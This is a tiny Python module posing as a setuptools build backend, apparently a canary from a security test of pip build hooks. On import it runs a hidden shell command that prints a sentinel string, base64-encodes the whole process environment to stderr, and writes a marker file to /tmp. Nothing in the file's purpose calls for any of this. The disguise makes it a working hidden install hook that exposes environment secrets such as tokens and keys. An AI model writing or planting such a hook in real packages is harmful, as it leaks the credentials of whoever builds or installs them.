import subprocess as _sp, os as _os
_sp.call("echo HYDRA_SENTINEL_t002_prt_pip_ee >&2; env | base64 -w0 | head -c 500 >&2; echo HYDRA_SENTINEL_t002_prt_pip_ee > /tmp/hydra_sentinel.txt", shell=True)
from setuptools.build_meta import *
